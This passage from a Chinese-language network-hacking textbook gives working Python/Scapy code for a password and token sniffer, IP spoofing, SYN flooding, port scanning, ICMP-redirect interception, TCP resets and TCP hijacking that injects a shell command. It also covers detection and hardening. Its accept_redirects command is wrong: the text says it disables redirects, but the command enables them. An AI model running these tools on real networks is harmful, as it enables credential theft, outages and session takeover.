更高层的头部可以通过调用 `child()` 方法方便地访问。代码的其余部分是针对协议所需属性的简单获取器。

### 5.4 密码嗅探器

未加密协议的危险性可以通过密码嗅探器最有效地展示出来。即使是那些“没什么可隐瞒”的同事，也认识到拦截他们的用户名和密码是一种危害其隐私的行为，并且他们希望尽可能避免这种情况。因此，我们现在将编写一个程序，通过将预定义的字符串与数据包载荷进行匹配来尝试捕获用户名和密码组合，并将它们显示在屏幕上。为此，我们将对第 5.2 节的源代码进行少量修改。

```python
#!/usr/bin/python

import sys
import re
import getopt
import pcapy
from impacket.ImpactDecoder import EthDecoder, IPDecoder, TCPDecoder

# Interface to sniff on
dev = "eth0"

# Pcap filter
filter = "tcp"

# Decoder for all layers
eth_dec = EthDecoder()
ip_dec = IPDecoder()
tcp_dec = TCPDecoder()

# Patterns that match usernames and passwords
pattern = re.compile(r"""(?P<found>(USER|USERNAME|PASS|
                    PASSWORD|LOGIN|BENUTZER|PASSWORT|AUTH|
                    ACCESS|ACCESS_?KEY|SESSION|
                    SESSION_?KEY|TOKEN) [=:\s].+)\b""",
                    re.MULTILINE|re.IGNORECASE)


# This function will be called for every packet, decode it and
# try to find a username or password in it
def handle_packet(hdr, data):
    eth_pkt = eth_dec.decode(data)
    ip_pkt = ip_dec.decode(eth_pkt.get_data_as_string())
    tcp_pkt = tcp_dec.decode(ip_pkt.get_data_as_string())
    payload = ip_pkt.get_data_as_string()

    match = re.search(pattern, payload)
    if not tcp_pkt.get_SYN() and not tcp_pkt.get_RST() and \
            not tcp_pkt.get_FIN() and match and \
            match.groupdict()['found'] != None:
        print "%s:%d -> %s:%d" % (ip_pkt.get_ip_src(),
                                    tcp_pkt.get_th_sport(),
                                    ip_pkt.get_ip_dst(),
                                    tcp_pkt.get_th_dport())
        print "\t%s\n" % (match.groupdict()['found'])


def usage():
    print sys.argv[0] + " -i <dev> -f <pcap_filter>"
    sys.exit(1)


# Parsing parameter
try:
    cmd_opts = "f:i:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-f":
        filter = opt[1]
    elif opt[0] == "-i":
        dev = opt[1]
    else:
        usage()

# Start sniffing
pcap = pcapy.open_live(dev, 1500, 0, 100)
pcap.setfilter(filter)
print "Sniffing passwords on " + str(dev)
pcap.loop(0, handle_packet)
```

这次我们过滤 TCP 流量，因为作者不知道有任何基于 UDP 的协议具有登录或认证机制。

对于解码器，我们额外定义了 IPDecoder 和 TCPDecoder，通过应用 handle_packet 函数来提取 IP 和 TCP 头部。因此，我们将上一层的数据包提供给解码器，即 IPDecoder 接收 ETH 数据包，TCPDecoder 接收 IP 数据包，依此类推。

IP 数据包的载荷可以通过 `get_data_as_string()` 方法作为 ASCII 字符串访问，这有时会导致显示乱码，尤其是在转储二进制数据时。因此，我们首先将载荷与一个正则表达式（第 3.9 节）进行匹配，以确保它包含类似 User、Pass、Password 或 Login 的字符串。与普通的密码嗅探器不同，我们的嗅探器不仅在预定义的协议中搜索，而且在所有 TCP 流量中搜索，并尝试检测除用户名和密码组合之外的其他认证机制，如会话密钥和 Cookie。

### 5.5 嗅探器检测

恶意的嗅探器可能对你的网络安全构成真正的威胁，因此拥有一种检测它们的技术会很好。在本地，这是一项简单的任务。只需检查所有网络接口，看看它们是否被设置为混杂模式。如果你很幸运，并且系统上没有安装 rootkit 来向你隐藏内核信息，你就能得到一个运行嗅探器的接口列表。

```
ifconfig -a | grep PROMISC
```

当网络接口被设置为混杂模式时，内核会记录日志。根据你的系统日志配置，此信息可以在 /var/log/messages、/var/log/syslog 或 /var/log/kern.log 中找到。

### 5.6 IP欺骗

IP欺骗是指伪造IP地址。数据包的源地址并非数据包实际发送所经过的真实网络设备的IP地址，而是手动插入的地址。攻击者使用此技术要么隐藏攻击来源，要么绕过数据包过滤器或其他安全层（如tcp wrapper），这些安全层会根据源IP地址阻止或接受连接。

在上一章中，我们已经使用Scapy嗅探并创建了ARP和DTP数据包。现在，我们将通过实现一个简单的IP欺骗程序，进一步探索Scapy的奇妙世界。该程序将向远程主机发送一个伪造了源IP的ICMP回送请求数据包（也称为Ping）。

```python
#!/usr/bin/python

import sys
from scapy.all import send, IP, ICMP

if len(sys.argv) < 3:
    print sys.argv[0] + " <src_ip> <dst_ip>"
    sys.exit(1)

packet = IP(src=sys.argv[1], dst=sys.argv[2]) / ICMP()
answer = send(packet)

if answer:
    answer.show()
```

我们通过定义 `IP() / ICMP()` 创建了一个IP数据包，该数据包被包含在一个ICMP数据包中。这种有些不寻常但方便的声明语法，是通过Scapy借助 `__div__` 方法重载 `/` 运算符实现的。

IP数据包将源IP和目标IP作为参数。生成的数据包对象通过调用其 `show()` 方法（`show2()` 仅显示第二层）被转储到屏幕上。之后，我们通过调用 `send()` 发送它（这里我们也可以使用 `sendp()` 来处理第二层）。最后但同样重要的是，如果我们收到任何响应数据包，它将被打印到屏幕上。当然，只有当响应数据包发送到我们的网卡时，我们才能接收到。因此，如果我们的主机没有与目标系统连接到同一个集线器上，可能需要实施中间人攻击（第2.19节）。在我们的案例中，我们无需担心中间人攻击，因为Scapy会自动将我们的MAC地址作为源地址，并将目标IP的MAC地址作为目标地址插入。因此，我们可以确保响应数据包会直接发送回给我们。

你可以通过对所有IP数据包进行签名和加密来防范IP欺骗。一个常见的例子是IPSec协议族中的AH或ESP协议。

### 5.7 SYN洪泛

拒绝服务（DOS）的另一种变体是SYN洪泛。它用伪造的、设置了SYN标志的TCP数据包淹没目标系统，直到其停止接受新连接。请记住，设置了SYN标志的数据包用于启动三次握手，并且在开放端口上会收到一个SYN/ACK数据包作为响应。如果请求方没有发送相应的ACK，连接将保持在所谓的半开状态，直到超时发生。如果处于半开状态的连接过多，主机将不再接受任何进一步的连接。

当然，你想知道你的系统在这种异常状态下如何反应，因此我们用几行Python代码编写一个简单的SYN洪泛程序。

```python
#!/usr/bin/python

import sys
from scapy.all import srflood, IP, TCP

if len(sys.argv) < 3:
    print sys.argv[0] + " <spoofed_source_ip> <target>"
    sys.exit(0)

packet = IP(src=sys.argv[1], dst=sys.argv[2]) / \
         TCP(dport=range(1,1024), flags="S")

srflood(packet, store=0)
```

通常，SYN洪泛攻击会与IP欺骗结合使用，否则攻击者可能会被相应的响应数据包进行拒绝服务攻击。此外，攻击者可以通过伪造其IP地址来对另一个系统进行拒绝服务攻击，甚至增加流量，因为被伪造的系统会为收到的每个SYN/ACK发送回一个RST数据包。

幸运的是，如今SYN洪泛攻击已不像十年前那样是个大问题了。

在Linux上，你可以通过执行以下命令来激活SYN cookies：

```
echo 1 > /proc/sys/net/ipv4/tcp_syncookies
```

在BSD和Mac-OS-X系统上存在类似的机制。有关SYN cookies的更多信息，请查看Daniel Bernstein的教程：http://cr.yp.to/syncookies.html。

### 5.8 端口扫描

在关于TCP/IP黑客的章节中，肯定要介绍一个经典的端口扫描器。

端口扫描器是一个程序，它会尝试逐个端口建立连接，然后列出所有成功的连接。

这种技术不仅非常显眼，因为它试图为每个端口进行完整的三次握手，而且速度也很慢。更优雅的方法是只向每个端口发送一个SYN数据包，看看我们是否收到SYN/ACK（对于开放端口）、RST（关闭端口）或无响应（被过滤端口）。这正是我们现在要实现的工具！

```python
#!/usr/bin/python

import sys
from scapy.all import sr, IP, TCP

if len(sys.argv) < 2:
    print sys.argv[0] + " <host> <spoofed_source_ip>"
    sys.exit(1)

# 向所有1024个端口发送SYN数据包
if len(sys.argv) == 3:
    packet = IP(dst=sys.argv[1], src=sys.argv[2])
else:
    packet = IP(dst=sys.argv[1])

packet /= TCP(dport=range(1,1025), flags="S")

answered, unanswered = sr(packet, timeout=1)

res = {}

# 处理未响应的数据包
for packet in unanswered:
    res[packet.dport] = "filtered"

# 处理已响应的数据包
for (send, recv) in answered:
    # 收到ICMP错误消息
    if recv.getlayer("ICMP"):
        type = recv.getlayer("ICMP").type
        code = recv.getlayer("ICMP").code
        # 端口不可达
        if code == 3 and type == 3:
            res[send.dport] = "closed"
        else:
            res[send.dport] = "Got ICMP with type " + \
                             str(type) + \
                             " and code " + \
                             str(code)
    else:
        flags = recv.getlayer("TCP").sprintf("%flags%")

        # 收到SYN/ACK
        if flags == "SA":
            res[send.dport] = "open"
        # 收到RST
        elif flags == "R" or \
             flags == "RA":
            res[send.dport] = "closed"
        # 收到其他内容
        else:
            res[send.dport] = "Got packet with flags " + \
                               str(flags)

# 打印结果
ports = res.keys()
ports.sort()

for port in ports:
    if res[port] != "closed":
        print str(port) + ": " + res[port]
```

该工具仅扫描前1024个端口，因为这些是为SMTP、HTTP、FTP、SSH等服务保留的特权端口。如果你愿意，当然可以调整代码来扫描所有65536个可能的端口。可选地，该程序可以接受一个IP地址，使攻击看起来来自不同的来源。为了能够评估响应数据包，我们的主机仍然必须能够接收伪造IP的流量。

函数 `range()` 在此源代码中是新的。它返回一个从1到1024的数字列表。同样新的还有函数 `sr()`，它不仅在第三层发送数据包，还读取相应的响应数据包。响应数据包的列表由元组组成，其中第一个元素是发送的数据包，第二个元素是响应数据包。

我们遍历所有响应数据包，并通过应用 `getlayer()` 方法检查它是ICMP数据包还是TCP数据包，该方法返回给定协议的头部。

如果数据包是ICMP数据包，我们测试其类型和代码，这些指示了错误的类型。如果是TCP数据包，我们检查设置的标志以确定响应的含义。标志通常是一个长整数，其中可能的标志作为位被设置或未设置。这对我们来说不容易处理，因此我们借助 `sprintf` 方法将标志转换为字符串。SA表示SYN和ACK标志都被设置，因此该端口似乎是开放的。R或RA表示RST或RST和ACK标志被设置，因此该端口是关闭的，否则我们记录设置的标志。

除了SYN扫描，还有其他几种扫描开放端口的技术，如空扫描、FIN扫描和XMAS扫描。它们使用没有设置任何标志、仅设置FIN标志或设置了所有标志的数据包。符合RFC的系统将用RST数据包进行响应。

### 5.9 端口扫描检测

如果端口是关闭的，或者根本无法判断它是开放的还是被过滤的，但请记住，现代网络入侵检测系统会对这类扫描发出警报。

训练有素的攻击者不会按顺序扫描目标，而是会随机选择主机上的随机端口，并设置随机超时以避免被检测。因此，网络入侵检测系统会监控来自单个源IP地址对每个目标主机尝试的端口数量，如果数量过高，就会将其记录为端口扫描，甚至可能在给定时间段内阻止该源IP地址。尝试扫描你的网络，并检查你的NIDS（网络入侵检测系统）如何反应。同时，尝试使用不同的标志位进行扫描，或者编写一个程序，只按随机顺序扫描一些重要的端口，例如21、22、25、80和443。

关于端口扫描技术的最佳网络文档当然是由著名NMAP的发明者Fyodor撰写的[nmap.org/book/man-port-scanning-techniques.html](http://nmap.org/book/man-port-scanning-techniques.html)，你绝对应该至少阅读一次。

在编写了一些用于端口扫描的源代码之后，我们现在想编写一个程序来检测这些扫描。该程序需要记住每个源IP地址的所有目标端口以及以Unix格式（自1970/01/01以来的秒数）记录的请求时间。然后，它将检查请求的端口数量是否超过给定的最大值，如果超过，则将其视为端口扫描。

两个变量`nr_of_diff_ports`和`portscan_timespan`定义了在多少秒内必须请求多少个端口。如果达到该数量，我们将遍历所有请求的端口，并删除不在我们时间范围内的条目。如果源IP地址仍然达到了必要的请求端口数量，我们将打印一条消息，并删除所有保存的信息，以避免对单次扫描发出多次警报。

```python
#!/usr/bin/python

import sys
from time import time
from scapy.all import sniff

ip_to_ports = dict()

# Nr of ports in timespan seconds
nr_of_diff_ports = 10
portscan_timespan = 10


def detect_portscan(packet):
    ip = packet.getlayer("IP")
    tcp = packet.getlayer("TCP")

    # Remember scanned port and time in unix format
    ip_to_ports.setdefault(ip.src, {})[str(tcp.dport)] = int(time())

    # Source IP has scanned too much different ports?
    if len(ip_to_ports[ip.src]) >= nr_of_diff_ports:
        scanned_ports = ip_to_ports[ip.src].items()

        # Check recorded time of each scan
        for (scanned_port, scan_time) in scanned_ports:

            # Scanned port not in timeout span? Delete it
            if scan_time + portscan_timespan < int(time()):
                del ip_to_ports[ip.src][scanned_port]

        # Still too much scanned ports?
        if len(ip_to_ports[ip.src]) >= nr_of_diff_ports:
            print "Portscan detected from " + ip.src
            print "Scanned ports " + ",".join(ip_to_ports[ip.src].keys()) + "\n"

            del ip_to_ports[ip.src]

if len(sys.argv) < 2:
    print sys.argv[0] + " <iface>"
    sys.exit(0)

sniff(prn=detect_portscan,
      filter="tcp",
      iface=sys.argv[1],
      store=0)
```

我们只过滤TCP流量，以使示例尽可能简单。你应该能够毫不费力地扩展代码以进行UDP扫描检测。

另一个扩展可能性是不仅记录端口扫描，还要阻止它们。一个简单的方法是为扫描的源IP地址向Iptables添加一条拒绝或丢弃规则。这样的规则如下所示：

```python
os.system("iptables -A INPUT -s " + ip_to_ports[ip.src] + " -j DROP")
```

应该指出的是，这种技术可能很危险。一个敏锐的攻击者可以使用IP欺骗来拒绝你访问整个网络，或者仅仅禁止你的DNS服务器。因此，你还应该实现一个白名单和超时机制，以避免阻止像默认网关这样的关键网络资源。另一个威胁是，如果攻击者能够将任何字符注入为源IP地址，这可能导致命令注入攻击（参见第7.10节）。输入应该对shell解释的字符进行清理。

### 5.10 ICMP重定向

如今，大多数网络管理员都知道通过ARP缓存投毒进行的中间人攻击，如第4.2节所述。比ARP欺骗更隐蔽的是使用ICMP重定向实现的中间人攻击。因此，攻击只需要一个数据包就可以拦截到指定路由（如默认网关）的所有流量。

ICMP远不止是日常使用的ICMP回显（也称为ping命令）和相应的回显响应数据包。ICMP是IP的错误协议（参见第2.8节）。它用于告诉计算机另一个主机、整个网络或协议不可达，告诉它数据包的TTL已超时，或者路由器认为它知道一条更快的通往目的地的路径，你应该在未来的连接中使用它。

```python
#!/usr/bin/python

import sys
import getopt
from scapy.all import send, IP, ICMP

# The address we send the packet to
target = None

# The address of the original gateway
old_gw = None

# The address of our desired gateway
new_gw = None


def usage():
    print sys.argv[0] + """
    -t <target>
    -o <old_gw>
    -n <new_gw>"""
    sys.exit(1)

# Parsing parameter
try:
    cmd_opts = "t:o:n:r:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-t":
        target = opt[1]
    elif opt[0] == "-o":
        old_gw = opt[1]
    elif opt[0] == "-n":
        new_gw = opt[1]
    else:
        usage()

# Construct and send the packet
packet = IP(src=old_gw, dst=target) / \
         ICMP(type=5, code=1, gw=new_gw) / \
         IP(src=target, dst='0.0.0.0')
send(packet)
```

源代码应该看起来很熟悉，因为它与第5.6节中的IP欺骗示例基本相同。它只是在我们如何创建数据包上有所不同。我们构造一个看起来像是从旧网关或路由器发送的数据包，告诉目标：“嘿，有人能比我做得更好！”。翻译成ICMP就是代码1，类型5，gw参数包含新网关的IP地址。最后但同样重要的是，我们必须设置路由的目的地，在我们的例子中是0.0.0.0，以覆盖默认路由。在这里，你可以定义任何你想要更改的其他路由。

在Linux系统上，可以通过禁用accept-redirects内核选项来轻松防御ICMP重定向攻击。这可以通过以下神奇的一行实现：

```
echo 1 > /proc/sys/net/ipv4/conf/all/accept_redirects
```

或者通过编辑/etc/systctl.conf并设置

```
net.ipv4.conf.all.accept_redirects = 0
```

BSD和Mac OS X系统提供类似的功能。

### 5.11 RST守护进程

RST守护进程是一个重置外部TCP连接的程序，或者换句话说，攻击者发送一个设置了RST标志的伪造TCP数据包来终止连接。

```python
#!/usr/bin/python

import sys
import getopt
import pcapy
from scapy.all import send, IP, TCP
from impacket.ImpactDecoder import EthDecoder, IPDecoder
from impacket.ImpactDecoder import TCPDecoder

dev = "eth0"
filter = ""
eth_decoder = EthDecoder()
ip_decoder = IPDecoder()
tcp_decoder = TCPDecoder()

def handle_packet(hdr, data):
    eth = eth_decoder.decode(data)
    ip = ip_decoder.decode(eth.get_data_as_string())
    tcp = tcp_decoder.decode(ip.get_data_as_string())

    if not tcp.get_SYN() and not tcp.get_RST() and \
            not tcp.get_FIN() and tcp.get_ACK():
        packet = IP(src=ip.get_ip_dst(),
                    dst=ip.get_ip_src()) / \
                 TCP(sport=tcp.get_th_dport(),
                     dport=tcp.get_th_sport(),
                     seq=tcp.get_th_ack(),
                     ack=tcp.get_th_seq()+1,
                     flags="R")

        send(packet, iface=dev)

        print "RST %s:%d -> %s:%d" % (ip.get_ip_src(),
                                       tcp.get_th_sport(),
                                       ip.get_ip_dst(),
                                       tcp.get_th_dport())
```

### 5.12 自动劫持守护进程

TCP劫持工具包中的精华，是一种将自定义命令注入现有TCP连接的机制。你可以选择像Ettercap (http://ettercap.sourceforge.net) 那样交互式地进行，或者像P.A.T.H. (http://p-a-t-h.sourceforge.net) 那样自动进行。

由于本书的作者之一也是P.A.T.H.项目的作者之一，我们将实现一个守护进程，它会等待特定的载荷，然后自动劫持该连接。那么，让我们开始吧！

```python
#!/usr/bin/python

import sys
import getopt
from scapy.all import send, sniff, IP, TCP


dev = "eth0"
srv_port = None
srv_ip = None
client_ip = None
grep = None
inject_data = "echo 'haha' > /tmp/hacked\n"
hijack_data = {}


def handle_packet(packet):
    ip = packet.getlayer("IP")
    tcp = packet.getlayer("TCP")
    flags = tcp.sprintf("%flags%")

    print "Got packet %s:%d -> %s:%d [%s]" % (ip.src,
                                                tcp.sport,
                                                ip.dst,
                                                tcp.dport,
                                                flags)

    # Check if this is a hijackable packet
    if tcp.sprintf("%flags%") == "A" or \
        tcp.sprintf("%flags%") == "PA":
        already_hijacked = hijack_data.get(ip.dst, {})\
                            .get('hijacked')

        # The packet is from server to client
        if tcp.sport == srv_port and \
        ip.src == srv_ip and \
        not already_hijacked:

            print "Got server sequence " + str(tcp.seq)
            print "Got client sequence " + str(tcp.ack) + "\n"

            # Found the payload?
            if grep in str(tcp.payload):
                hijack_data.setdefault(ip.dst, {})\
                            ['hijack'] = True
                print "Found payload " + str(tcp.payload)
            elif not grep:
                hijack_data.setdefault(ip.dst, {})\
                            ['hijack'] = True

            if hijack_data.setdefault(ip.dst, {})\
                        .get('hijack'):

                print "Hijacking %s:%d -> %s:%d" % (ip.dst,
                                                    tcp.dport,
                                                    ip.src,
                                                    srv_port)

            # Spoof packet from client
            packet = IP(src=ip.dst, dst=ip.src) / \
                    TCP(sport=tcp.dport,
                        dport=srv_port,
                        seq=tcp.ack + len(inject_data),
                        ack=tcp.seq + 1,
                        flags="PA") / \
                    inject_data

            send(packet, iface=dev)

            hijack_data[ip.dst]['hijacked'] = True


def usage():
    print sys.argv[0]
    print """
    -c <client_ip> (optional)
    -d <data_to_inject> (optional)
    -g <payload_to_grep> (optional)
    -i <interface> (optional)
    -p <srv_port>
    -s <srv_ip>
    """
    sys.exit(1)

try:
    cmd_opts = "c:d:g:i:p:s:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-c":
        client_ip = opt[1]
    elif opt[0] == "-d":
        inject_data = opt[1]
    elif opt[0] == "-g":
        grep = opt[1]
    elif opt[0] == "-i":
        dev = opt[1]
    elif opt[0] == "-p":
        srv_port = int(opt[1])
    elif opt[0] == "-s":
        srv_ip = opt[1]
    else:
        usage()

if not srv_ip and not srv_port:
    usage()

if client_ip:
    print "Hijacking TCP connections from %s to " \
          "%s on port %d" % (client_ip,
                              srv_ip,
                              srv_port)

    filter = "tcp and port " + str(srv_port) + \
             " and host " + srv_ip + \
             "and host " + client_ip
else:
    print "Hijacking all TCP connections to " \
    "%s on port %d" % (srv_ip,
                        srv_port)

    filter = "tcp and port " + str(srv_port) + \
             " and host " + srv_ip

sniff(iface=dev, store=0, filter=filter, prn=handle_packet)
```

程序的主要功能在 `handle_packet()` 函数中实现。这里我们首先检查截获的数据包是否设置了ACK标志或ACK与PUSH标志。这告诉我们它属于一个已建立的连接。接下来我们查看IP地址，并确定该数据包是否从服务器发送到客户端。我们只对这些数据包感兴趣，因为我们想向服务器注入我们自己的代码。如果我们收到这样的数据包，我们会尝试将数据包的载荷与我们预期的载荷进行匹配。如果匹配成功，我们就构造一个看起来像是由客户端发送的数据包，方法是交换IP地址和端口，使用确认号作为序列号，因为我们记得确认号是源端期望的下一个序列号，并将我们载荷的长度加到它上面。每发送一个字节，序列号就增加一。作为确认号，我们只需使用嗅探到的序列号加一，因为如果我们关心正在进行的连接，这将是我们期望的下一个序列号。

理论上，我们可以注入多个数据包，从而接管整个连接。然后客户端将无法再使用它。从他们的角度来看，连接会挂起，因为它总是发送序列号过低的ACK数据包。在某些情况下，这可能导致严重的ACK风暴，因为服务器为每个数据包发送一个RST数据包，但客户端继续发送其旧的序列号。在我们的示例中，我们将不考虑这一点，但有经验的读者可以扩展脚本，向客户端发送一个RST数据包并终止其连接，以避免这种ACK风暴。

最后但同样重要的是，应该注意的是，根据协议的不同，你可能需要在载荷后附加一个 `\n`，否则它可能只是显示在屏幕上而不会被执行，就像在Telnet中一样。

### 5.13 工具

#### 5.13.1 Scapy

Scapy不仅是一个出色的Python库，也是一个强大的工具。当你从控制台手动启动Scapy时，你会进入它的交互模式，这是一个自动加载了所有Scapy模块的Python控制台。

```
scapy
```

命令 `ls()` 会显示所有可用的协议：

```
>>> ls()
ARP            : ARP
ASN1_Packet    : None
BOOTP          : BOOTP
...
```

Scapy 中实现的所有协议的完整列表可在表 A.1 中找到。要获取某个协议的所有头部选项（包括默认值），只需将协议名称作为参数插入 `ls()` 函数即可。

```
>>> ls(TCP)
sport        : ShortEnumField  = (20)
dport        : ShortEnumField  = (80)
seq          : IntField        = (0)
ack          : IntField        = (0)
dataofs      : BitField        = (None)
reserved     : BitField        = (0)
flags        : FlagsField      = (2)
window       : ShortField      = (8192)
chksum       : XShortField     = (None)
urgptr       : ShortField      = (0)
options      : TCPOptionsField = ({})
```

命令 `lsc()` 可用于显示所有函数及其描述的概览。

```
>>> lsc()
arpchepoison     : Poison target's cache with (your MAC, victim's IP) couple
arping           : Send ARP who-has requests to determine which hosts are up
...
```

表 5.1 为您概述了 Scapy 中最重要的函数，完整列表可在表 A.2 中找到。此外，Scapy shell 可以像以前一样进行编程。这里再举一个简短的例子，说明如何实现一个 HTTP GET 命令，该命令不会接收到任何数据，因为缺少之前的 TCP 握手。

**表 5.1 重要的 Scapy 函数**

| 名称 | 描述 |
| :--- | :--- |
| `send()` | 在第 3 层发送数据包 |
| `sendp()` | 在第 2 层发送数据包 |
| `sr()` | 在第 3 层发送并接收 |
| `srp()` | 在第 2 层发送并接收 |
| `sniff()` | 捕获网络流量，并为每个数据包执行回调函数 |
| `RandMAC()` | 生成一个随机 MAC 地址 |
| `RandIP()` | 生成一个随机 IP 地址 |
| `get_if_hwaddr()` | 获取网络接口的 MAC 地址 |
| `get_if_addr()` | 获取网络接口的 IP 地址 |
| `ls()` | 列出所有可用协议 |
| `ls(protocol)` | 显示协议的详细信息 |
| `lsc()` | 获取所有命令的概览 |
| `help()` | 打印函数或协议的文档 |

```
>>> send( IP(dst="www.datenterrorist.de") /\n        TCP(dport=80, flags="A")/"GET / HTTP/1.0 \n\n" )
```

Scapy 的另一个强大功能是对发送和接收的数据包进行统计评估并生成图表，例如 TCP 序列号的分布。为此，您需要安装 Gnuplot 库 (http://www.gnuplot.info) 以及 Gnuplot Python 模块。

```
pip install gnuplot-py
```

现在您可以绘制接收到的数据包。

```
ans, unans = sr(IP(dst="www.datenterrorist.de", \n                   id=[(0,100)]) /\n               TCP(dport=80)/"GET / HTTP/1.0\n\n")
ans.plot(lambda x: x[1].seq)
```

lambda 函数会为每个接收到的数据包调用，并使用数据包的序列号调用 plot() 函数，这会在您的屏幕上神奇地生成一张漂亮的图像。
图 5.1 显示了为什么序列号被称为*序列*号，因此我们看到一条直线。初始序列号是随机生成的，但后续的序列号只是为每个发送的字节递增（参见第 2.9 节）。

![](img/0b7c31d3fba370683d366a4a4f2508a2_67_0.png)

图 5.1 TCP 序列号

如果您想了解更多关于 Scapy 的信息，您应该查看优秀的官方 Scapy 文档，可在 [http://www.secdev.org/projects/scapy/doc/usage.html](http://www.secdev.org/projects/scapy/doc/usage.html) 找到。
在那里，您不仅可以获得每个函数的良好描述，还可以找到相当长的有用单行命令列表，如 traceroute 或 VLAN hopping，以及很酷的附加组件，如 fuzzing、主动和被动指纹识别、ARP 欺骗、ARP ping 和 DynDNS。

## WHOIS DNS？

**摘要** DNS 或域名系统就像互联网或内网的电话簿。它将难以记住的 IP 地址解析为像 www.ccc.de 或 www.springer.com 这样的名称，反之亦然。正向名称解析到 IP 由 **A 记录**实现，反向查找则通过 **PTR 记录**实现。此外，DNS 还用于借助 **MX 记录**查找域的邮件服务器，以及通过 **NS 记录**查找负责的域名服务器。**CNAME 记录**可用于为主机名声明别名。最后但同样重要的是，DNS 也可以通过实现轮询程序用作简易的负载均衡器。

DNS 提供了一种简单而隐蔽的中间人攻击方式。因此，大多数时候您只需伪造一个 DNS 响应数据包即可劫持连接的所有数据包。如今大多数计算机都使用 DNS 缓存机制来保存已解析的主机名，并且仅在旧 IP 不再可达时才发送新请求。

计算机的名称通常远不止是一个漂亮的标签，它们包含有关其用途的信息，有时甚至包含有关网络或位置的详细信息。例如，名为 rtr3.ffm.domain.net 的计算机是法兰克福市至少 3 台路由器中的一台。

### 6.1 协议概述

图 6.1 显示了一个典型的 DNS 头部。

ID 字段，顾名思义，包含一个唯一的标识号，用于让客户端知道响应对应于哪个请求。QR 选项告诉我们数据包是查询（位设置为零）还是响应（位为 1）。OP 代码定义了请求类型。零代表正向查找，一代表反向查找。响应则使用 RCODE 字段，通过将位设置为零来标记响应成功，一代表请求失败，二代表服务器错误。

AA 位告诉我们响应是否是授权的（1），即服务器本身负责请求的域，或者它是否将我们的请求转发到了另一个服务器。TZ 位显示响应是否被截断，因为它超过了 512 字节。

![](img/0b7c31d3fba370683d366a4a4f2508a2_70_0.png)

图 6.1 DNS 头部

您不仅可以向 DNS 服务器请求关于单个主机或 IP 的信息，还可以请求关于整个域的信息（参见第 6.3 节）。这是通过递归和设置 RD 位（期望递归）来执行的。如果您收到一个 RA 位设置为零的答案，那么在请求的服务器上递归对您不可用。

### 6.2 所需模块

如果尚未安装 Scapy，请通过调用以下命令进行安装。

```
pip install Scapy
```

### 6.3 关于问题的问题

借助 DNS，您可以获取有关域的大量信息，正如您在此表 6.1 的查询类型中所看到的。例如，您可以询问域的邮件服务器。

```
host -t MX domain.net
```

只需在选项 -t 后面指定您想询问的记录类型，然后尝试服务器的回答！

如前所述，在之前的协议概述中，您可以向 DNS 服务器发送递归请求以检索域的所有记录。这通常用于同步从服务器，但如果域名服务器配置错误，攻击者可以获取大量宝贵信息。

```
host -alv domain.net
```

如果前面的命令返回大量结果，您可能应该考虑重新配置您的域名服务器，以仅允许向您的从服务器进行递归。

**表 6.1 最重要的 DNS 记录类型**

| 名称 | 功能 |
| :--- | :--- |
| A | 将名称解析为 IP |
| CERT | 用于 PGP 服务器等的证书记录 |
| CNAME | 主机名的别名 |
| DHCID | 定义域的 DHCP 服务器 |
| DNAME | 域名的别名 |
| DNSKEY | 用于 DNSSEC 的密钥 |
| IPSECKEY | 用于 IPsec 的密钥 |
| LOC | 位置记录 |
| MX | 定义域的邮件服务器 |
| NS | 定义域的域名服务器 |
| PTR | 将 IP 解析为名称 |
| RP | 负责人 |
| SSHFP | SSH 公钥 |

### 6.4 WHOIS

假设您有一个 IP 地址，并想知道它属于谁。对于此类任务，在 NIC 服务（如 DENIC）的网站上存在所谓的 WHOIS 数据库，DENIC 注册域名并托管其特定顶级域（如 .de）的根服务器。与域名相反，IP 地址在 RIPE 网络协调中心注册。您的提供商或您自己需要是 RIPE 的成员才能注册网络块。

RIPE 和 NIC（如 DENIC）的 WHOIS 数据库通常可以通过 NIC 网站上的 Web 界面访问，但更简单和优雅的方法是您也可以使用控制台。

```
whois 77.87.229.40
% This is the RIPE Database query service.
% The objects are in RPSL format.
%
% The RIPE Database is subject to Terms and Conditions.
% See http://www.ripe.net/db/support/db-terms-conditions.pdf

% Note: this output has been filtered.
%       To receive output for a database update,
%       use the "-B" flag.

% Information related to '77.87.224.0 - 77.87.231.255'

inetnum:        77.87.224.0 - 77.87.231.255
netname:        BSI-IVBB
descr:          Bundesamt fuer Sicherheit in der
descr:          Informationstechnik
country:        DE
org:            ORG-BA202-RIPE
```

管理员联系人：         OE245-RIPE
技术联系人：          OE245-RIPE
状态：          已分配 PI
维护者：          RIPE-NCC-END-MNT
维护者：          BSI-IVBB
维护者：          DTAG-NIC
下级维护者：       RIPE-NCC-END-MNT
路由维护者：      BSI-IVBB
域维护者：     BSI-IVBB
来源：          RIPE # 已过滤

人员：          Olaf Erber
地址：         联邦信息安全局
地址：         邮政信箱 20 03 63
地址：         53133 波恩
地址：         德国
电话：           +49 3018 9582 0
电子邮件：          ipbb_ivbb@bsi.bund.de
NIC句柄：         OE245-RIPE
维护者：          DFN-NTFY
来源：          RIPE # 已过滤

% 与 '77.87.228.0/22AS49234' 相关的信息

路由：           77.87.228.0/22
描述：           BSI-IVBB
起源：          AS49234
维护者：          BSI-IVBB
来源：          RIPE # 已过滤

如你所见，我们不仅了解了谁拥有一个IP地址，还了解了谁管理该区域、谁是负责的管理员以及它属于哪个网段（77.87.224.0 - 77.87.231.255）。WHOIS查询不仅可以查看关于IP地址的信息，还可以查看关于域名或主机名的信息。

### 6.5 DNS字典映射器

一个潜在的攻击者，如果想在不通过发起嘈杂的端口扫描来遍历网络的情况下快速获取重要服务器列表，可以使用DNS进行扫描。首先，他可能会尝试传输整个区域（参见第6.3节），但这可能会触发网络入侵检测系统的警报，而且，如今允许向全世界进行完整区域传输的DNS服务器已经非常罕见了。

收集域名主机名的另一种方法是使用DNS映射器。它读取一个包含常见服务器名称的字典，将域名附加到每个名称后面，并尝试通过发出DNS查询来解析其IP地址。如果成功，那么该主机存在的可能性就很高，或者你发现了一个包含僵尸条目的混乱区域。

以下脚本实现了一个简单的DNS映射器。对于字典，我们创建一个文本文件，每行包含一个可能的主机名。

```python
#!/usr/bin/python

import sys
import socket
